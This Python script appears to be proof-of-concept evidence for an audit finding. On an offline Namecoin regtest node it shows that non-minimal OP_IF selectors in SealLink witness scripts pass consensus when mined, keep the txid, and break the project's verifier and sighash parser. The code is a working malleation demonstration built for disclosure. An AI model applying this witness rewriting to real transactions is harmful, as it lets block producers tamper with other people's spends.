#!/usr/bin/env python3
"""
SUPPLEMENTARY live evidence for LEDGER-01 (NOT a stand-alone PoC: needs a local Namecoin Core nc28.0 binary).

Shows on a private, offline `namecoind -regtest` node (no peers, temp datadir, removed afterwards) that for the
exact SealLink `single_use_1_of_2` P2WSH witnessScript compiled by tools/seallink_ref.py:

  1. a spend whose OP_IF selector is `00` instead of `""` (grantee branch) or `02` instead of `01` (issuer branch)
     is REJECTED by standard mempool policy (SCRIPT_VERIFY_MINIMALIF) -> ordinary third parties cannot relay it;
  2. the very same transaction is ACCEPTED by nc28.0 CONSENSUS when a block producer puts it into a block
     (`generateblock` bypasses mempool policy, exactly like a miner's own template);
  3. txid(canonical witness) == txid(malleated witness): the selector is not signed, so the block producer can
     rewrite it in somebody else's transaction.

SealLink Profile W (spec/SPEC-02-ledger-and-names.md:197, tools/seallink_verifier.py:2528-2565) then refuses the
confirmed, consensus-valid transaction (see poc_witness_selector_malleability.py).

Usage: python3 supp_live_nc28_selector_consensus.py --bin-dir /path/to/namecoin-28.0/bin [--repo <repo>]
Ends with `CONFIRMED: ...` (exit 0) or `NOT REPRODUCED: ...` (exit 1).
"""
from __future__ import annotations

import argparse
import json
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ap = argparse.ArgumentParser()
ap.add_argument("--repo", default=None)
ap.add_argument("--bin-dir", required=True)
ARGS = ap.parse_args()


def _repo_root() -> Path:
    if ARGS.repo:
        return Path(ARGS.repo).resolve()
    p = Path(__file__).resolve()
    for cand in [p] + list(p.parents):
        if (cand / "tools" / "seallink_verifier.py").exists():
            return cand
    raise SystemExit("NOT REPRODUCED: repo root not found (pass --repo)")


ROOT = _repo_root()
sys.dont_write_bytecode = True
sys.path.insert(0, str(ROOT / "tools"))
import build_draft11_suite as bd11  # noqa: E402  (pure-python raw-tx encoder + ECDSA signer used by the repo's own fixtures)
import seallink_ref as sl  # noqa: E402

BIN = Path(ARGS.bin_dir).resolve()
DATADIR = Path(tempfile.mkdtemp(prefix="ledger-nc28-selector-"))
with socket.socket() as s_:
    s_.bind(("127.0.0.1", 0))
    PORT = s_.getsockname()[1]
BASE = [str(BIN / "namecoin-cli"), "-regtest", f"-datadir={DATADIR}", f"-rpcport={PORT}", "-rpcconnect=127.0.0.1"]


def cli(*args, wallet: bool = True, ok_fail: bool = False):
    cmd = BASE + (["-rpcwallet=w"] if wallet else []) + [a if isinstance(a, str) else json.dumps(a) for a in args]
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
    if p.returncode != 0:
        if ok_fail:
            return {"__error__": p.stderr.strip()}
        raise RuntimeError(f"{args[0]} failed: {p.stderr.strip()[:300]}")
    out = p.stdout.strip()
    try:
        return json.loads(out)
    except ValueError:
        return out


def main() -> int:
    node = subprocess.Popen(
        [str(BIN / "namecoind"), "-regtest", f"-datadir={DATADIR}", f"-rpcport={PORT}", "-rpcbind=127.0.0.1", "-rpcallowip=127.0.0.1",
         "-server=1", "-listen=0", "-connect=0", "-dnsseed=0", "-fixedseeds=0", "-natpmp=0", "-txindex=1", "-fallbackfee=0.0002",
         "-acceptnonstdtxn=0", "-printtoconsole=0"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    try:
        for _ in range(120):
            try:
                subprocess.run(BASE + ["getblockcount"], capture_output=True, text=True, timeout=10, check=True)
                break
            except Exception:
                time.sleep(0.5)
        else:
            print("NOT REPRODUCED: namecoind did not start")
            return 1
        ver = cli("getnetworkinfo", wallet=False)
        print("node:", ver["subversion"], "| chain:", cli("getblockchaininfo", wallet=False)["chain"], "| peers:", ver["connections"], "| policy: -acceptnonstdtxn=0")
        cli("createwallet", "w", wallet=False)
        addr = cli("getnewaddress", "", "bech32")
        ret_spk = bytes.fromhex(cli("getaddressinfo", addr)["scriptPubKey"])
        cli("generatetoaddress", 110, addr)

        sk_iss = sl.deterministic_privkey("ledger-live:issuer")
        sk_gr = sl.deterministic_privkey("ledger-live:grantee")
        pol = {"kind": "branch", "template": "single_use_1_of_2", "keys": {"issuer": sl.compressed_pubkey(sk_iss), "grantee": sl.compressed_pubkey(sk_gr)}}
        spk, ws = sl.compile_script_policy(pol)
        dec = cli("decodescript", ws.hex(), wallet=False)
        p2wsh_addr = dec["segwit"]["address"]
        assert dec["segwit"]["hex"] == spk.hex()
        print("SealLink single_use_1_of_2 witnessScript:", ws.hex())
        print("P2WSH scriptPubKey:", spk.hex(), "address:", p2wsh_addr)

        all_ok = True
        for branch, sk, canon, mal in (("grantee (OP_ELSE)", sk_gr, b"", b"\x00"), ("issuer  (OP_IF)", sk_iss, b"\x01", b"\x02")):
            fund_txid = cli("sendtoaddress", p2wsh_addr, "0.01")
            cli("generatetoaddress", 1, addr)
            ftx = cli("getrawtransaction", fund_txid, True, wallet=False)
            vout = next(o["n"] for o in ftx["vout"] if o["scriptPubKey"]["hex"] == spk.hex())
            vins = [{"prev_txid": fund_txid, "prev_vout": vout, "script_sig": b"", "sequence": 0xFFFFFFFD}]
            vouts = [(950_000, ret_spk)]  # 50,000 base-unit fee (>= nc28.0 minrelaytxfee 100,000/kvB)
            unsigned = sl.parse_raw_tx(bd11._encode_raw_tx(2, vins, vouts))
            sighash = sl.compute_bip143_sighash(unsigned, 0, ws, 1_000_000, 0x01)
            sig = bd11._ecdsa_sign_bip66(sighash, sk)
            tx_canon = bd11._encode_raw_tx(2, vins, vouts, witnesses=[[sig, canon, ws]])
            tx_mal = bd11._encode_raw_tx(2, vins, vouts, witnesses=[[sig, mal, ws]])
            d_c = cli("decoderawtransaction", tx_canon.hex(), wallet=False)
            d_m = cli("decoderawtransaction", tx_mal.hex(), wallet=False)
            acc_c = cli("testmempoolaccept", [tx_canon.hex()], wallet=False)[0]
            acc_m = cli("testmempoolaccept", [tx_mal.hex()], wallet=False)[0]
            print(f"--- {branch}: canonical selector {canon.hex()!r} vs malleated selector {mal.hex()!r}")
            print(f"    txid canonical  = {d_c['txid']}  wtxid = {d_c['hash']}")
            print(f"    txid malleated  = {d_m['txid']}  wtxid = {d_m['hash']}")
            print(f"    testmempoolaccept canonical : allowed={acc_c.get('allowed')}")
            print(f"    testmempoolaccept malleated : allowed={acc_m.get('allowed')} reject-reason={acc_m.get('reject-reason')!r}")
            blk = cli("generateblock", addr, [tx_mal.hex()], wallet=False)
            bhash = blk["hash"] if isinstance(blk, dict) else None
            mined = cli("getrawtransaction", d_m["txid"], True, wallet=False)
            utxo = cli("gettxout", fund_txid, vout, wallet=False)
            print(f"    generateblock([malleated]) -> block {bhash}; tx confirmations={mined.get('confirmations')} txinwitness[1]={mined['vin'][0]['txinwitness'][1]!r}; gettxout(seal)={'null (spent)' if utxo in (None, '') else utxo}")
            ok = (
                d_c["txid"] == d_m["txid"] and d_c["hash"] != d_m["hash"]
                and acc_c.get("allowed") is True and acc_m.get("allowed") is False
                and mined.get("confirmations", 0) >= 1 and mined["vin"][0]["txinwitness"][1] == mal.hex()
                and utxo in (None, "")
            )
            all_ok = all_ok and ok

        # arbiter_or_both (an OwnerScriptPolicy): "both parties" branch with a DER-SHAPED truthy selector ending in 0x81.
        # tools/nc_rpc_adapter.py:_extract_sighash_bytes would read that selector as a non-SIGHASH_ALL signature.
        sk_a, sk_b = sorted([sl.deterministic_privkey("ledger-live:a"), sl.deterministic_privkey("ledger-live:b")], key=sl.compressed_pubkey)
        pol_ab = {"kind": "branch", "template": "arbiter_or_both",
                  "keys": {"a": sl.compressed_pubkey(sk_a), "b": sl.compressed_pubkey(sk_b), "arbiter": sl.compressed_pubkey(sl.deterministic_privkey("ledger-live:arb"))}}
        spk_ab, ws_ab = sl.compile_script_policy(pol_ab)
        addr_ab = cli("decodescript", ws_ab.hex(), wallet=False)["segwit"]["address"]
        fund_txid = cli("sendtoaddress", addr_ab, "0.01")
        cli("generatetoaddress", 1, addr)
        ftx = cli("getrawtransaction", fund_txid, True, wallet=False)
        vout = next(o["n"] for o in ftx["vout"] if o["scriptPubKey"]["hex"] == spk_ab.hex())
        vins = [{"prev_txid": fund_txid, "prev_vout": vout, "script_sig": b"", "sequence": 0xFFFFFFFD}]
        vouts = [(950_000, ret_spk)]
        unsigned = sl.parse_raw_tx(bd11._encode_raw_tx(2, vins, vouts))
        sighash = sl.compute_bip143_sighash(unsigned, 0, ws_ab, 1_000_000, 0x01)
        sig_a, sig_b = bd11._ecdsa_sign_bip66(sighash, sk_a), bd11._ecdsa_sign_bip66(sighash, sk_b)
        der_like = bytes.fromhex("3006020101020101") + b"\x81"
        tx_canon = bd11._encode_raw_tx(2, vins, vouts, witnesses=[[b"", sig_a, sig_b, b"\x01", ws_ab]])
        tx_mal = bd11._encode_raw_tx(2, vins, vouts, witnesses=[[b"", sig_a, sig_b, der_like, ws_ab]])
        d_c = cli("decoderawtransaction", tx_canon.hex(), wallet=False)
        d_m = cli("decoderawtransaction", tx_mal.hex(), wallet=False)
        acc_c = cli("testmempoolaccept", [tx_canon.hex()], wallet=False)[0]
        acc_m = cli("testmempoolaccept", [tx_mal.hex()], wallet=False)[0]
        cli("generateblock", addr, [tx_mal.hex()], wallet=False)
        mined = cli("getrawtransaction", d_m["txid"], True, wallet=False)
        import nc_rpc_adapter as nca  # noqa: E402  (repo adapter helper, pure function)
        sh_bytes = nca._extract_sighash_bytes(mined["vin"][0]["txinwitness"])
        print(f"--- arbiter_or_both both-branch: canonical selector '01' vs DER-shaped truthy selector {der_like.hex()!r}")
        print(f"    same txid: {d_c['txid'] == d_m['txid']}; testmempoolaccept canonical allowed={acc_c.get('allowed')}, malleated allowed={acc_m.get('allowed')} ({acc_m.get('reject-reason')!r})")
        print(f"    generateblock([malleated]) -> confirmations={mined.get('confirmations')}; adapter _extract_sighash_bytes(mined witness) = {sh_bytes}  (both real signatures are SIGHASH_ALL)")
        all_ok = all_ok and d_c["txid"] == d_m["txid"] and acc_c.get("allowed") is True and acc_m.get("allowed") is False and mined.get("confirmations", 0) >= 1 and sh_bytes == [1, 1, 0x81]
        if all_ok:
            print("CONFIRMED: Namecoin Core nc28.0 consensus accepts non-minimal OP_IF selectors (`00` for false, `02` for true) on the SealLink single_use_1_of_2 P2WSH script when mined, mempool policy rejects them, and txid is unchanged -> any block producer can rewrite the selector of a third party's transaction")
            return 0
        print("NOT REPRODUCED: at least one branch did not behave as claimed (see lines above)")
        return 1
    finally:
        try:
            subprocess.run(BASE + ["stop"], capture_output=True, text=True, timeout=30)
            node.wait(timeout=60)
        except Exception:
            node.kill()
        shutil.rmtree(DATADIR, ignore_errors=True)


if __name__ == "__main__":
    sys.exit(main())
